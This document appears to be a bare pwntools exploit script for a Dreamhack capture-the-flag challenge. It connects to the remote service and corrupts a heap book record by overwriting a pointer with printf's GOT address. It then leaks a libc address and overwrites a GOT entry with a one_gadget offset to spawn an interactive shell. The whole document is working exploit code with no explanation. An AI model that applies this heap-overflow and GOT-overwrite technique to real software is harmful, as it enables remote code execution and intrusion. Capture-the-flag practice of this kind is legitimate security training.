from pwn import *

context.arch='amd64'

HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'host3.dreamhack.games', 11269
r = remote(HOST, PORT)

def register(n, price, author, title):
    r.sendlineafter(b'Menu: ', b'1')
    r.sendlineafter(b': ', b'%d'%n)
    r.sendlineafter(b': ', b'%d'%price)
    r.sendlineafter(b': ', author)
    r.sendlineafter(b':', title)

def info(idx, option):
    r.sendlineafter(b': ', b'2')
    r.sendlineafter(b': ', b'%d'%idx)
    r.sendlineafter(b': ', b'%d'%option)

def delete(idx):
    r.sendlineafter(b': ', b'3')
    r.sendlineafter(b': ', b'%d'%idx)

def edit(idx, option, data):
    r.sendlineafter(b'Menu: ', b'4')
    r.sendlineafter(b'Index: ', b'%d'%idx)
    r.sendlineafter(b'Info?: ', b'%d'%option)
    if type(data) == int:
        r.sendlineafter(b'Data: ', b'%d'%data)
    else:
        r.sendlineafter(b'Data: ', data)

def exit():
    r.sendlineafter(b': ', b'5')

printf_got = 0x404028

r.sendafter(b'?: ', b'A')

register(0, 0x100, b'AAAA', b'BBBB')
register(0, 0x100, b'CCCC', b'DDDD')

payload = flat([
    b'A'*0x30,
    0,0x31,0,0x100,
    printf_got
])
edit(0, 4, payload)

info(1,3)
libc = u64(r.recvline().strip().ljust(8,b'\x00'))-0x61c90

payload = flat([
    b'A'*0x30,
    0,0x31,0,0x100,
    0x404000
])
edit(0, 4, payload)

sh=libc+0xe3b01
edit(1, 3, b'A'*0x20+p64(sh))

r.interactive()